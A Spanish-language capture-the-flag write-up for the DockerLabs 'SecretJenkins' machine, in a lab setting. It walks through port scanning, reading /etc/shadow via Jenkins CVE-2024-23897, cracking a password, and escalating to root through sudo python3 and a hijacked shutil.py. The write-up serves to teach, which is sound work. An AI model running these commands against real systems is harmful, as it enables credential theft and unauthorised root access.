# SecretJenkins (DockerLabs) — Writeup

Dificultad: fácil

Esta máquina es el ejemplo perfecto de por qué no puedes dejar un servicio de Jenkins sin actualizar ni medio minuto. Entre configuraciones mal ajustadas y software desactualizado, terminas regalando las llaves de casa al primero que pase con un poco de curiosidad. Es una ruta típica de aprendizaje donde pasas de un CVE crítico a una escalada de privilegios clásica.

IP de laboratorio: `172.17.0.2`

---

## Planteamiento

El ataque comienza identificando una instancia de Jenkins vulnerable a lectura arbitraria de archivos. Tras extraer el hash del usuario desde el sistema, obtenemos acceso por SSH. Una vez dentro, encadenamos una escalada de privilegios a través de permisos sudo mal configurados y una inyección de código mediante el secuestro de librerías en un script ejecutable como root.

---

## Paso 0: desplegar el laboratorio

```bash
unzip SecretJenkins.zip
sudo bash auto_deploy.sh SecretJenkins.tar
```

---

## Paso 1: escaneo de puertos

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 172.17.0.2
```

El escaneo devuelve dos servicios abiertos: el 22 para SSH y el 8080. El 8080 es donde vive Jenkins. Si ves un Jenkins, lo primero que miras es la versión para comprobar si tiene algo que explote solo con mirarlo, y esta vez no defrauda.

---

## Paso 2: explotación de Jenkins (CVE-2024-23897)

Al navegar al puerto 8080, confirmamos que es Jenkins 2.441. Este bicho es famoso por permitir leer archivos locales si le envías la carga adecuada. Busqué un script en Python para explotar el CVE-2024-23897 y poder leer archivos del sistema.

```bash
python3 jenkins_exploit.py --url http://172.17.0.2:8080 --file /etc/passwd
python3 jenkins_exploit.py --url http://172.17.0.2:8080 --file /etc/shadow
```

Con el `/etc/shadow` en la mano, solo queda tirar de John the Ripper para sacar la contraseña del usuario bobby. Una vez tengo la password, entro por SSH sin más historias.

---

## Paso 3: escalada de privilegios

Ya dentro como bobby, toca ver qué podemos hacer. Un `sudo -l` rápido me dice que puedo ejecutar `python3` como el usuario pinguinito. Siendo que GTFOBins es el mejor amigo del hombre, escalar a ese usuario es un trámite.

```bash
sudo -u pinguinito /usr/bin/python3 -c 'import os; os.system("/bin/bash")'
```

Ahora que soy pinguinito, busco archivos con permisos raros o scripts que corra root. Hay un script por ahí que el usuario root ejecuta, pero que yo puedo modificar. La jugada aquí es crear un `shutil.py` falso en el mismo directorio. Cuando el script ejecute un `import shutil`, Python cogerá el mío en lugar del del sistema, ejecutando lo que yo quiera con privilegios de root.

```bash
echo "import os; os.system('/bin/bash')" > shutil.py
# Ejecutar el script que corre root
sudo /ruta/al/script/vulnerable.sh
```

Al ejecutarse, el script importa mi librería maliciosa y me suelta una shell de root.

---

## Conclusión

La lección aquí es que el software desactualizado es una puerta abierta, pero la configuración de privilegios es el verdadero clavo en el ataúd. Tener sudo para ejecutar un intérprete como Python es, básicamente, ser root. No le des permisos de ejecución sobre archivos a usuarios que no deberían tener control sobre el entorno de ejecución. 

A mí lo que más me mosquea de esta máquina es lo fácil que es caer en la trampa del secuestro de librerías; si eres desarrollador o sysadmin, asegúrate siempre de que tus scripts no importen módulos de directorios donde cualquier usuario pueda escribir. Es un error de novato, pero se sigue viendo en entornos reales demasiado a menudo.

---

Basado en el writeup de IHATEFW: https://github.com/IHATEFW/Writeups/blob/main/DockerLabs-Facil/SecretJenkins.md
